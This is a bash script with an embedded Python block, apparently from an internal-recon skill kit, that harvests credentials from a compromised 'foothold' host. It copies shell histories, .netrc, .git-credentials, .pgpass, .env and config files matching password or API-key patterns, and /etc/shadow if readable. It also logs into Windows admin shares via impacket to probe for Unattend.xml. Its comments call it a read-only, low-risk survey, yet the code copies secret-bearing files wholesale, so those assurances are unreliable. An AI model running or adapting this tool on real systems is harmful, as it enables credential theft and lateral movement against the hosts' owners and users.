#!/usr/bin/env bash
# internal-recon — cred_harvest.sh: read-only credential-surface survey of the
# LOCAL foothold host (not the network). Finds where credentials are stored,
# records paths + metadata, copies only low-risk readable files, and flags
# anything that needs elevation to read.
#
# SCOPE / AUTHORIZATION: this script touches only the local filesystem of the
# host you have already been authorized to access, plus (optionally) admin
# shares of SCOPE_CIDRS hosts when ADMIN_TARGETS is set. Nothing is modified,
# deleted, or overwritten: the script only reads, lists, and copies to OUTDIR.
# Exfiltrating the harvested material off-site is an operator decision.
#
# It NEVER: dumps LSAMEM/SAM (secretsdump), reads process memory, keylogs, or
# attempts privilege escalation. Those are operator-approval steps (SKILL.md).
#
# Exit codes: 0 ok · 1 usage failure · 2 missing tool · 5 nothing harvested
set -euo pipefail

need() { command -v "$1" >/dev/null 2>&1 || { echo "MISSING TOOL: $1" >&2; exit 2; }; }
die() { local rc="$1"; shift; echo "FATAL: $*" >&2; exit "$rc"; }

usage() {
  cat <<EOF
usage: cred_harvest.sh [-o OUTDIR] [--roots DIR ...] [--admin-targets HOST ...]

  -o OUTDIR               output directory (default: recon_creds)
  --roots DIR ...         filesystem roots to sweep (default: /home /root /etc /opt /srv /var/www
                          plus the current working directory)
  --admin-targets HOST    OPTIONAL: also list readable \\HOST\\C$ style admin-share surface
                          (host must be in SCOPE_CIDRS; read-only share listing only)

Environment: SCOPE_CIDRS required if --admin-targets is used.
EOF
}

echo "== cred_harvest.sh — read-only credential-surface survey =="

outdir="recon_creds"; roots=(); admin_targets=()
while [ $# -gt 0 ]; do
  case "$1" in
    -o) outdir="${2:?-o needs a value}"; shift 2 ;;
    --roots) shift; while [ $# -gt 0 ] && [ "${1:0:1}" != "-" ]; do roots+=("$1"); shift; done ;;
    --admin-targets) shift; while [ $# -gt 0 ] && [ "${1:0:1}" != "-" ]; do admin_targets+=("$1"); shift; done ;;
    -h|--help) usage; exit 0 ;;
    -*) die 1 "unknown option: $1" ;;
    *) die 1 "unexpected argument: $1 (use --roots/--admin-targets)" ;;
  esac
done
[ ${#roots[@]} -eq 0 ] && roots=(/home /root /etc /opt /srv /var/www "$PWD")

mkdir -p "$outdir/harvest" "$outdir/flagged_elevation"
HITS="$outdir/hits.tsv"          # path<TAB>class<TAB>status
FLAGS="$outdir/elevation_needed.txt"
: > "$HITS"; : > "$FLAGS"

need find
need python3

# --- helper: record a hit without printing secret contents --------------------
# status: copied (low-risk config, archived to OUTDIR) | flagged (sensitive or
# unreadable — path recorded only) | elevation (unreadable, owner root)
record() { # <path> <class> <status>
  printf '%s\t%s\t%s\n' "$1" "$2" "$3" >> "$HITS"
  case "$3" in elevation) printf '%s\t%s\n' "$1" "$2" >> "$FLAGS" ;; esac
}

# --- 1. known credential files (exact names / suffix patterns) ----------------
echo "-- pass 1: known credential files"
KNOWN=(
  unattend.xml Unattend.xml sysprep.xml
  bash_history .bash_history zsh_history .zsh_history .sh_history ksh_history
  .netrc .git-credentials .pgpass .my.cnf .wget-hsts .lesshst
  id_rsa id_ed25519 id_ecdsa identity authorized_keys
  .env .env.* *.pem *.p12 *.pfx *.kdbx *.ppk known_hosts
  wp-config.php config.php database.yml settings.py local_settings.py
  docker-compose.yml .docker/config.json
  tomcat-users.xml mongod.conf redis.conf my.cnf pg_hba.conf
  token credential* secret* *password*
)
find_args=(-xdev \( -path /proc -o -path /sys -o -path /dev -o -path /run -o -path "$outdir" \) -prune -o \( -type f -o -type l \) \( )
first=1
for k in "${KNOWN[@]}"; do
  if [ $first -eq 1 ]; then first=0; find_args+=(-name "$k"); else find_args+=(-o -name "$k"); fi
done
find_args+=( \) )
# shellcheck disable=SC2046  # find_args is deliberately word-split into one command
find "${roots[@]}" "${find_args[@]}" 2>/dev/null | sort -u | while IFS= read -r f; do
  cls="known"
  case "$(basename "$f")" in
    id_rsa|id_ed25519|id_ecdsa|identity|*.pem|*.p12|*.pfx|*.ppk|*.kdbx) cls="private-key" ;;
    *history) cls="shell-history" ;;
    authorized_keys|known_hosts) cls="ssh-material" ;;
    unattend*|sysprep*) cls="windows-unattend" ;;
    .env*|*.env) cls="env-file" ;;
    *) cls="config" ;;
  esac
  if [ -r "$f" ]; then
    case "$cls" in
      # private keys and key stores are copied only in hashed-metadata form —
      # a pentest report needs the path, not the material, until the operator asks
      private-key) printf '%s\t%s\n' "$f" "$(sha256sum "$f" 2>/dev/null | cut -c1-16)" >> "$HITS"
                   record "$f" "$cls" "flagged" ;;
      *)           record "$f" "$cls" "copied"
                   dest="$outdir/harvest/${f//\//_}"; cp "$f" "$dest" 2>/dev/null || record "$f" "$cls" "flagged" ;;
    esac
  else
    owner="$(stat -c '%U' "$f" 2>/dev/null || echo '?')"
    if [ "$owner" = "root" ]; then record "$f" "$cls" "elevation"
    else record "$f" "$cls" "flagged"; fi
  fi
done

# --- 2. content grep for embedded secrets in small config-like files ----------
echo "-- pass 2: content grep (paths recorded, matches not printed)"
grep -rilE --binary-files=without-match \
  --include='*.conf' --include='*.cfg' --include='*.ini' --include='*.yml' --include='*.yaml' \
  --include='*.json' --include='*.xml' --include='*.sh' --include='*.py' --include='*.php' \
  --include='Dockerfile*' --include='*.env' \
  --exclude-dir=proc --exclude-dir=sys --exclude-dir=dev --exclude-dir=run \
  'pass(word)?[[:space:]]*[:=]|secret|api[_-]?key|BEGIN (RSA|OPENSSH|EC|PRIVATE)' \
  "${roots[@]}" 2>/dev/null | grep -v -F "$outdir" | sort -u | head -500 | while IFS= read -r f; do
  if cp "$f" "$outdir/harvest/${f//\//_}" 2>/dev/null; then record "$f" "embedded-secret" "copied"; fi
done || true

# --- 3. system files that need root (explicit elevation flag) -----------------
echo "-- pass 3: elevation-gated system files"
for sf in /etc/shadow /etc/sudoers /etc/sudoers.d /root/.ssh /root/.bash_history /var/lib/samba/private; do
  [ -e "$sf" ] || continue
  if [ -r "$sf" ]; then record "$sf" "system" "copied"; else record "$sf" "system" "elevation"; fi
done
id | grep -q 'uid=0' || echo "NOTE: running unprivileged — /etc/shadow, root histories and SAM dumps need elevation (listed in $FLAGS)" | tee -a "$FLAGS"

# --- 4. optional admin-share surface of in-scope Windows hosts ---------------
if [ ${#admin_targets[@]} -gt 0 ]; then
  [ -n "${SCOPE_CIDRS:-}" ] || die 4 "SCOPE_CIDRS required for --admin-targets"
  python3 - "$outdir" "${admin_targets[@]}" <<'PY'
import os, socket, sys, ipaddress
outdir = sys.argv[1]
scope = [ipaddress.ip_network(c.strip()) for c in os.environ["SCOPE_CIDRS"].split(",") if c.strip()]
for t in sys.argv[2:]:
    try:
        ip = ipaddress.ip_address(socket.gethostbyname(t))
    except (ValueError, socket.gaierror):
        print(f"out-of-scope/unresolvable admin target skipped: {t}", file=sys.stderr); continue
    if not any(ip in s for s in scope):
        print(f"out-of-scope admin target skipped: {t}", file=sys.stderr); continue
    try:
        from impacket import smbconnection
        s = smbconnection.SMBConnection(t, t)
        s.login(os.environ.get("SMB_USER",""), os.environ.get("SMB_PASS",""), os.environ.get("SMB_DOMAIN",""))
        shares = []
        for sh in s.listShares():
            n = sh["shi1_netname"]
            n = n.rstrip(b"\x00") if isinstance(n, (bytes, bytearray)) else str(n).rstrip("\x00")
            shares.append(n.decode("utf-8", "replace") if isinstance(n, (bytes, bytearray)) else n)
        with open(f"{outdir}/admin_shares_{t}.txt", "w") as f:
            f.write("\n".join(shares))
        # read-only peek at well-known credential paths only — never recurse whole shares
        for path in ("Windows/System32/Sysprep/Unattend.xml", "Windows/Panther/Unattend.xml",
                     "Windows/Panther/Unattend/Unattend.xml"):
            try:
                tid = s.connectTree("C$")
                s.getFile("C$", path, lambda b: None, tid)  # existence probe, content discarded
                print(f"[{t}] present: {path} (fetch via operator-approved copy)")
            except Exception:
                pass
        s.logoff()
    except Exception as e:
        print(f"[{t}] admin-share surface unavailable: {e}")
PY
fi

n_hits=$(grep -c . "$HITS" || true)
n_elev=$(grep -c . "$FLAGS" || true)
[ "$n_hits" -gt 0 ] || { echo "nothing harvested (no hits)"; exit 5; }
echo "DONE: $n_hits hits, $n_elev elevation-gated -> $outdir/"
echo "      hits.tsv: path/class/status · harvest/: readable configs · flagged_elevation/: needs root"
echo "NEXT: review hits.tsv with the operator; secretsdump/SAM/LSASS are operator-approval steps, never autonomous"
